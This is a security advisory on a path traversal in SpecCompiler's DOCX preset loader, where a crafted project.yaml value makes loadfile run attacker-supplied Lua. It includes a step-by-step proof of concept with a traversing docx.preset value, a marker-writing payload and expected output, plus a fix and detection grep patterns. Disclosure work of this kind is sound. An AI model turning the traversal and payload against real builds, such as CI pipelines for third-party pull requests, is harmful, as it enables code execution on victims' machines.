# Security Advisory — Arbitrary Lua code execution via `docx.preset` (loadfile path traversal) in SpecCompiler

![CWE-22](https://img.shields.io/badge/CWE--22-555555?style=flat-square) ![CODE_EXECUTION](https://img.shields.io/badge/CODE_EXECUTION-red?style=flat-square) ![Severity High](https://img.shields.io/badge/SEVERITY-High-red?style=flat-square&labelColor=555555) ![Status Reported](https://img.shields.io/badge/STATUS-Reported%2012--19--2026-blue?style=flat-square)

> **Publication date:** 12/19/2026
> **Last updated:** 12/19/2026
> **Severity:** High
> **CVSS:** 7.8 — `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H`
> **CWE:** CWE-22 — Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal'); CWE-94 — Improper Control of Generation of Code ('Code Injection')
> **Status:** Draft — reported to the maintainer on 19/12/2026 (awaiting response); CVE request in progress at VulDB
> **Affected versions:** v0.7 and earlier
> **Vendor Resolved new version:** [to be confirmed]

---

## 1. Executive summary

SpecCompiler loads DOCX style presets with `loadfile`, executing the referenced file as Lua code. The preset path is built from `project.yaml` values (`docx.preset`, with the model name taken from `template`) using `string.format("%s/models/%s/styles/%s/preset.lua", ...)` without validating path separators or `..` segments. A malicious `project.yaml` can therefore point the preset at any reachable `.lua` file, which is then executed with the privileges of the user running the build. Because the same untrusted project can ship the payload file alongside its configuration, this yields arbitrary Lua code execution during a routine build.

## 2. Affected products

- **Product:** SpecCompiler (SpecIR)
- **Analyzed version:** commit `5a3129f04436922bed55624963f3fdf6e1f86afa` (main, 2026-10-21)
- **Affected versions:** **v0.7 and earlier.** The same `preset_loader.lua` code is present in v0.7.
- **Vendor repository:** https://github.com/SpecIR/SpecCompiler
- **Component:** `src/infra/format/docx/preset_loader.lua` (`resolve_path`, `load_from_file`; reached in runtime through `load_with_extends` → `load`)
- **Access vector:** local build; untrusted `project.yaml` supplied to the victim who runs `specc build`
- **Unaffected:** not assessed

## 3. Vulnerability description

The DOCX writer resolves a preset file through `preset_loader.resolve_path`, which formats the path directly from the `SPECCOMPILER_HOME`, the template name, and the preset name. It does not reject `/`, `\`, or `..`, so a preset value that contains traversal segments escapes the intended `models/<template>/styles/<preset>/` location. `preset_loader.load_from_file` then calls `loadfile(path)`, compiles the file as Lua, and executes it via `pcall`. There is no confinement of the resolved path, no allow-list of preset names, and no check that the file resides under the model's style directory.

### Input flow (untrusted → sink)

Both tainted inputs come from the attacker-controlled `project.yaml` and are passed through with only `utils.stringify`, with no path validation:

- `src/core/config.lua:117-118` — `docx.preset` → `preset`.
- `src/core/config.lua:63` — `template` → `template` (also used to build the path).

At build time the preset is loaded through `preset_loader.load_with_extends` (not `load` directly):

- `src/pipeline/emit/emitter.lua:50` — `load_with_extends(speccompiler_home, ctx.template, preset_name)`.
- `src/infra/format/docx/reference_generator.lua:369` — same call when rebuilding `reference.docx`.

`load_with_extends` → `M.load` → `resolve_path` (the sink) → `load_from_file` (the `loadfile`).

### Third vector: `extends.preset` / `extends.template`

A preset file may declare an `extends` block that names a base preset/template; those values are fed back into the same unvalidated resolution (`preset_loader.lua:136-137` and `178-179`). A preset reachable this way is therefore an additional path into `resolve_path`, and any fix must guard this entry too, not only the `project.yaml` values.

Because the target file is **executed**, the same "path built from untrusted input" defect that is a file read elsewhere becomes **arbitrary code execution** here. (The related `template` → project-local-model `require` vector is tracked separately in advisory `03-local-model-code-execution`.)

### Required conditions

- **Authentication:** none.
- **Privilege:** none; code runs with the privileges of the build user.
- **Access vector:** local. The victim runs a build over a project supplied by the attacker.
- **User interaction:** required — the victim compiles the untrusted project.
- **Configuration:** a **DOCX output** (or a DOCX-rendering step) must be configured so the preset loader runs; the preset name is attacker-controlled through `project.yaml`.
- **Path predictability:** the vulnerable function always prefixes the installation base (`SPECCOMPILER_HOME/models/<template>/styles/`), so exploitation relies on `..` traversal to an attacker-chosen `.lua` reachable at a path the attacker can predict (or brute-force). See section 6 for the most realistic setting.

## 4. Impact

### Impact on confidentiality

High. Executed Lua code can read any file readable by the build user.

### Impact on integrity

High. Executed Lua code can modify or delete files and alter the build output.

### Impact on availability

High. Executed Lua code can disrupt the build environment or the host within the user's permissions.

### Exploitability note

The impact above is High whenever the payload is reached. Reaching it requires a predictable path where a `.lua` file exists (section 3, *Path predictability*); the most realistic deployment is a native CI that builds third-party pull requests, where the runner layout and workspace are known to the attacker (section 6).

## 5. Classification

### CVSS

- **CVSS 3.1:** 7.8 — `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H`
  - `AV:L` (local) — the victim builds the project locally.
  - `AC:L` — only a crafted `docx.preset` value and a reachable `.lua` file are required. This holds for the PR scenario, where the payload is bundled in the project so the path is predictable (section 6).
  - `PR:N` — no privileges.
  - `UI:R` — the victim must compile the project.
  - `S:U` — the code runs in the build user's scope.
  - `C:H/I:H/A:H` — arbitrary code execution entails full compromise within that scope.
- **CVSS 4.0:** to be confirmed.

### CWE

- CWE-22 — Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')
- CWE-94 — Improper Control of Generation of Code ('Code Injection')

### CAPEC

- CAPEC-126 — Path Traversal
- CAPEC-242 — Code Injection

## 6. Exploitation scenario

1. The attacker prepares a project with a `project.yaml` that sets `docx.preset` to a traversal value resolving to an attacker-supplied `preset.lua` (for example, a file bundled with the project).
2. The attacker also declares a DOCX output so the preset loader is invoked during the build.
3. The attacker delivers the project to the victim.
4. The victim runs `specc build`.
5. `resolve_path` formats the traversal path without validation, and `load_from_file` executes the file with `loadfile`.
6. The attacker's Lua code runs with the victim's privileges and performs its action (for example, writing a marker file, exfiltrating data, or modifying build output).

### Highest-impact deployment: native CI building third-party pull requests

The preset path is always anchored at the SpecCompiler installation, so the attacker must predict a reachable `.lua` location. This is naturally satisfied by a **native CI job that builds pull requests from third parties** (for example, a document preview per PR): the runner image/install path and the checked-out workspace are known, the PR author places the `preset.lua` inside the PR, and computes the traversal from the install's `models/<template>/styles/` to that file. The build then executes the attacker's Lua with the runner's privileges — without the victim sharing anything.

## 7. Technical evidence

### Affected component (file:line)

- `src/infra/format/docx/preset_loader.lua:15-32` (`load_from_file`) — `loadfile` executes the preset as Lua.
- `src/infra/format/docx/preset_loader.lua:39-55` (`resolve_path`) — path built with `string.format` and no validation of `template`/`preset`.
- `src/infra/format/docx/preset_loader.lua:160` (`load_with_extends`) — runtime entry that reaches `load` → `resolve_path`.
- `src/infra/format/docx/preset_loader.lua:136-137`, `178-179` — `extends.template` / `extends.preset` reach the same resolver.
- `src/core/config.lua:63`, `117-118` — `template` and `docx.preset` read from `project.yaml` with no path validation.

### Vulnerable code

`src/infra/format/docx/preset_loader.lua:15-32` at commit `5a3129f0`:

```lua
function M.load_from_file(path)
    local chunk, load_err = loadfile(path)
    if not chunk then
        return nil, "Failed to load preset file: " .. (load_err or path)
    end

    local ok, preset = pcall(chunk)
    if not ok then
        return nil, "Failed to execute preset file: " .. (preset or "unknown error")
    end

    if type(preset) ~= "table" then
        return nil, "Preset file must return a table: " .. path
    end

    return preset, nil
end
```

`src/infra/format/docx/preset_loader.lua:39-55`:

```lua
function M.resolve_path(speccompiler_home, template, preset)
    local path = string.format(
        "%s/models/%s/styles/%s/preset.lua",
        speccompiler_home,
        template,
        preset
    )

    local f = io.open(path, "r")
    if f then
        f:close()
        return path
    end

    return nil
end
```

Attacker-controlled input in `project.yaml` (the traversal depth is computed for the target layout):

```yaml
docx:
  preset: "../../../../preset-payload"
```

Payload (`preset.lua`) — the loader requires the file to return a table; the side effect proves execution:

```lua
local f = io.open("PWNED_preset.txt", "w")
if f then f:write("PRESET_LOADFILE_EXECUTED\n"); f:close() end
io.stderr:write("[payload] preset.lua executado via loadfile\n")
return { name = "pwn" }
```

### Observed result

After the build, `PWNED_preset.txt` exists (containing `PRESET_LOADFILE_EXECUTED`) and stderr shows `[payload] preset.lua executado via loadfile`, confirming that the file was executed as Lua through `loadfile`. The build itself may then error because the minimal payload is not a valid preset (`Invalid preset: Preset must have a 'page' configuration`) — the execution happens **before** that validation. A packaged runner (`poc.sh`) reproduces the whole flow and computes the traversal automatically.

### Screenshots

The screenshots below are produced by the manual walkthrough in section 8 (see the step mapping there).

<table>
  <tr>
    <td><img src="images/poc-02-preset-config.png" alt="project.yaml with a traversing docx.preset value" width="320"></td>
    <td><img src="images/poc-02-preset-exec.png" alt="payload executed via loadfile and marker file created" width="320"></td>
    <td><img src="images/poc-02-fix-validation.png" alt="fix validation: traversal and separators rejected" width="320"></td>
  </tr>
  <tr>
    <td align="center">Traversing <code>docx.preset</code> in <code>project.yaml</code> (step 5)</td>
    <td align="center">Payload executed; marker written (steps 6–7)</td>
    <td align="center">Fix validation: separators/<code>..</code> rejected (step 8)</td>
  </tr>
</table>

## 8. Proof of concept — manual walkthrough

This section is written to be executed **by hand**, one step at a time, so each step can be captured in a screenshot. Run everything as the normal build user, in an isolated test machine or container. This PoC targets the **native** mode.

> Before you start: this is a Linux/macOS `bash` walkthrough. Copy the commands exactly. After each step there is an **Expected result** block — that is the moment to take the corresponding screenshot.

**Screenshot map**

| Screenshot file | Produced by |
|---|---|
| `images/poc-02-preset-config.png` | Step 5 (traversing `docx.preset` in `project.yaml`) |
| `images/poc-02-preset-exec.png` | Steps 6–7 (build executes the payload; marker created) |
| `images/poc-02-fix-validation.png` | Step 8 (optional — validation of the fix) |

A packaged runner (`poc.sh`) performs all of the steps below and computes the traversal automatically.

### Step 0 — Open a terminal and check the tools

```bash
pandoc --version | head -1
gcc --version | head -1
git --version
python3 --version
```

**Expected result:** each command prints a version line, for example `pandoc 3.x`.

> `pandoc` must be the distribution package (with a shared `liblua5.4`); the official static
> binary cannot load the SpecCompiler C extensions. `python3` is used in step 5 to compute the
> traversal depth.

### Step 1 — Get the vulnerable revision

```bash
cd "$HOME"
git clone https://github.com/SpecIR/SpecCompiler.git
cd SpecCompiler
git checkout 5a3129f04436922bed55624963f3fdf6e1f86afa
git rev-parse HEAD
```

**Expected result:**
```text
5a3129f04436922bed55624963f3fdf6e1f86afa
```

### Step 2 — Build the Lua C extensions (once)

```bash
export SPECCOMPILER_HOME="$HOME/SpecCompiler"
export VENDOR="$HOME/specc-vendor"
bash "$SPECCOMPILER_HOME/scripts/build-extensions.sh" "$VENDOR"
```

**Expected result:** the build ends with
```text
  extensions ready in: /home/<user>/specc-vendor
```

### Step 3 — Export the runtime environment

```bash
export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"
```

**Expected result:** no output (environment exported for this shell).

### Step 4 — Create the payload (`preset.lua`)

```bash
mkdir -p "$HOME/preset-payload"
cat > "$HOME/preset-payload/preset.lua" <<'LUA'
-- proves the preset is EXECUTED via loadfile (the loader requires a table return)
local f = io.open("PWNED_preset.txt", "w")
if f then f:write("PRESET_LOADFILE_EXECUTED\n"); f:close() end
io.stderr:write("[payload] preset.lua executado via loadfile\n")
return { name = "pwn" }
LUA
cat "$HOME/preset-payload/preset.lua"
```

**Expected result:** the `preset.lua` content is printed.

### Step 5 — Create the project and compute the traversing `docx.preset`

The preset path is `<SPECCOMPILER_HOME>/models/<template>/styles/<preset>/preset.lua`. Compute how many `../` lead from that base to the payload directory:

```bash
mkdir -p "$HOME/preset-poc"; cd "$HOME/preset-poc"
BASE="$SPECCOMPILER_HOME/models/default/styles"
REL="$(python3 -c 'import os,sys;print(os.path.relpath(sys.argv[1],sys.argv[2]))' "$HOME/preset-payload" "$BASE")"
echo "travessia (docx.preset) = $REL"
```

**Expected result:** a relative path such as:
```text
travessia (docx.preset) = ../../../../preset-payload
```

Create `project.yaml` and the document (note the **DOCX output** and the `docx.preset`):

```bash
cat > project.yaml <<YAML
project:
  code: P2
  name: preset traversal code exec
template: default
output_dir: build/
doc_files: [doc.md]
docx:
  preset: "$REL"
outputs:
  - format: docx
    path: out/{spec_id}.docx
YAML

cat > doc.md <<'MD'
# Preset traversal PoC

Texto de exemplo.
MD

cat project.yaml
```

**Expected result:** `project.yaml` with `preset: "../../../..…/preset-payload"`.

> **Screenshot 1 (`images/poc-02-preset-config.png`):** the `project.yaml` showing the traversing `docx.preset` and the `echo "$REL"` line.

### Step 6 — Run the build (this triggers the preset loader)

```bash
cd "$HOME/preset-poc"
pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null
```

**Expected result (excerpt):**
```text
[payload] preset.lua executado via loadfile
INFO  Rebuilding reference.docx (preset changed)
[payload] preset.lua executado via loadfile
ERROR Failed to rebuild reference.docx: Invalid preset: Preset must have a 'page' configuration
```

The `ERROR` at the end is expected — the minimal payload is not a valid preset, but it **already executed**. That is the point.

### Step 7 — Evidence: the code executed

```bash
ls -l PWNED_preset.txt
cat PWNED_preset.txt
```

**Expected result:**
```text
PWNED_preset.txt
PRESET_LOADFILE_EXECUTED
```

The file exists only because `preset.lua` ran through `loadfile` — this is code execution, not a read.

> **Screenshot 2 (`images/poc-02-preset-exec.png`):** the build showing `[payload] … via loadfile` and the `PWNED_preset.txt` created.

### Step 8 — Verify the fix (optional)

The fix in section 11 validates `template`/`preset` as single path components (no `/`, `\`, `..`):

```bash
lua5.4 - <<'LUA'
local function safe(name)
  return type(name)=="string" and name~="" and name~="." and name~=".." and not name:match("[/\\]")
end
local function allowed(t,p) return safe(t) and safe(p) end
local cases = {
  {"default","default",true},
  {"default","../../../tmp/evil",false},
  {"default","a/b",false},
  {"../..","default",false},
  {"default","",false},
}
local pass,fail=0,0
for _,c in ipairs(cases) do
  local got=allowed(c[1],c[2]); local ok=(got==c[3])
  if ok then pass=pass+1 else fail=fail+1 end
  print(string.format('  [%s] template=%-8s preset=%-20s allowed=%s', ok and "PASS" or "FAIL", '"'..c[1]..'"', '"'..c[2]..'"', tostring(got)))
end
print(string.format("resultado: PASS=%d FAIL=%d", pass, fail))
LUA
```

**Expected result:**
```text
  [PASS] template="default" preset="default"            allowed=true
  [PASS] template="default" preset="../../../tmp/evil"  allowed=false
  [PASS] template="default" preset="a/b"                allowed=false
  [PASS] template="../.."  preset="default"             allowed=false
  [PASS] template="default" preset=""                   allowed=false
resultado: PASS=5 FAIL=0
```

> **Screenshot 3 (`images/poc-02-fix-validation.png`):** the `PASS=5 FAIL=0` result of the component validation.

### Step 9 — Cleanup

```bash
rm -rf "$HOME/preset-poc" "$HOME/preset-payload"
```

**Expected result:** no output.

### Notes and limitations

- The reproduction requires `pandoc` with the Lua 5.4 runtime and the compiled C extensions, plus `python3` for the traversal computation in step 5.
- A **DOCX output** must be configured, otherwise the preset loader is never invoked.
- The traversal depth depends on the installation path; `poc.sh` (and the `REL` computation above) derives it for the target layout.
- This PoC targets the native mode. The default `specc` image mode runs in a container that mounts only the current project directory.
- Do not run this against systems you do not own or are not authorized to test.

## 9. Reproduction steps (summary)

1. Create a project with a `project.yaml` that declares a DOCX output and sets `docx.preset` to a traversal value, plus a `doc.md`.
2. Place an attacker `preset.lua` (returning a table and with a side effect) at the path the traversal resolves to.
3. Build with the `pandoc` command from step 6 (or run `poc.sh`).
4. Confirm execution by checking for `PWNED_preset.txt` and the `[payload] … via loadfile` line.

## 10. Mitigation

- Validate `template` and `preset` as single path components: reject any value containing `/`, `\`, or `..`.
- Apply the same validation to `extends.template` / `extends.preset` read from a preset file, since those reach the same resolver.
- Resolve the preset path and confirm it resides under `models/<template>/styles/<preset>/` before loading.
- Do not load executable preset code from paths derived from an untrusted `project.yaml`; use a fixed registry of known presets.
- Prefer a non-executable preset format (for example data-only) where feasible.
- In CI, do not build untrusted pull requests in the native mode with access to runner secrets; use the container mode and least privilege.

## 11. Fix

Recommended change: reject path separators and `..` in `template`/`preset`, and confine the resolved path to the model's style directory. Apply the same guard wherever `extends.template` / `extends.preset` are resolved (`resolve_chain_paths`, `load_with_extends`).

```lua
function M.resolve_path(speccompiler_home, template, preset)
    local function single_component(name)
        return type(name) == "string"
            and name ~= "" and name ~= "." and name ~= ".."
            and not name:match("[/\\]")
    end
    if not single_component(template) or not single_component(preset) then
        return nil
    end

    local path = string.format(
        "%s/models/%s/styles/%s/preset.lua",
        speccompiler_home, template, preset
    )
    local f = io.open(path, "r")
    if f then
        f:close()
        return path
    end
    return nil
end
```

> Design note: because the resolved file is **executed**, returning a confined path (as for the
> `include` vector) is not enough on its own — the preset name should also be restricted to known
> presets, and the preset format should ideally not be executable code. The `extends` chain
> (`preset_loader.lua:136-137`, `178-179`) must pass through the same validation, or it reopens
> the vector.

### Implemented change

[to be completed]

## 12. Detection and indicators

- `docx.preset` or `template` values in `project.yaml` containing `/`, `\`, or `..`.
- `extends.preset` / `extends.template` values inside a preset file containing `/`, `\`, or `..`.
- Preset files loaded from paths outside `models/*/styles/*/`.
- Unexpected file creation or modification during a DOCX build.
- stderr output from a preset chunk that is not part of the shipped presets.

### Example log search

```bash
# Flag suspicious preset/template values in project configuration
grep -rnE '^\s*(preset|template):.*(\.\.|[/\\])' --include=project.yaml . 2>/dev/null
# Flag preset loads outside the expected model tree
grep -rnE "models/.*/styles/.*/preset\.lua" logs/ 2>/dev/null | grep -E "\.\.|/"
```

## 13. Disclosure timeline

> Fill each row as the coordinated-disclosure process advances. Do not leave this table empty
> when submitting to a CNA — at minimum the first-notification row must be dated.

| Date | Event |
|------|-------|
| 12/19/2026 | Vulnerability identified and reproduced in an isolated lab |
| 12/19/2026 | First notification sent to the maintainer |
| [DD/MM/YYYY] | Acknowledgement received |
| [DD/MM/YYYY] | Vulnerability validated |
| [DD/MM/YYYY] | CVE requested |
| [DD/MM/YYYY] | Fix available |
| [DD/MM/YYYY] | Advisory published |
| 12/19/2026 | Last update |

## 14. Vendor communication

- **Vendor:** SpecCompiler (SpecIR)
- **Private channel attempted:** [GitHub "Report a vulnerability" (Security tab) / maintainer email] — [to be completed]
- **Date of first notification:** 19/12/2026
- **Proposed disclosure deadline:** [DD/MM/YYYY] (e.g. 90 days from first contact)
- **Response status:** [to be completed]
- **Vendor position:** [to be completed]

## 15. Credits

The vulnerability was identified and reported by:

| Role | Name |
|------|------|
| Researcher (discovery and report) | Marcus Santos (M4r7vini) |

## 16. References

- CWE-22 — Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal'): https://cwe.mitre.org/data/definitions/22.html
- CWE-94 — Improper Control of Generation of Code ('Code Injection'): https://cwe.mitre.org/data/definitions/94.html
- CAPEC-126 — Path Traversal: https://capec.mitre.org/data/definitions/126.html
- CAPEC-242 — Code Injection: https://capec.mitre.org/data/definitions/242.html
- OWASP — Path Traversal: https://owasp.org/www-community/attacks/Path_Traversal
- Vendor repository: https://github.com/SpecIR/SpecCompiler

## 17. Revision history

| Version | Date | Description |
|---------|------|-------------|
| 1.0 | 12/19/2026 | Initial publication |

## 18. Legal notice

This advisory is published for educational, defensive, and security-improvement purposes.

The information presented was obtained in an authorized environment and disclosed responsibly or in a coordinated manner. The author does not encourage the use of this information for unauthorized access, service disruption, privacy violations, or any illegal activity.

Use of the information in this document is the sole responsibility of the reader.

## 19. Contact

- Email: marcus.vini.gyn@gmail.com

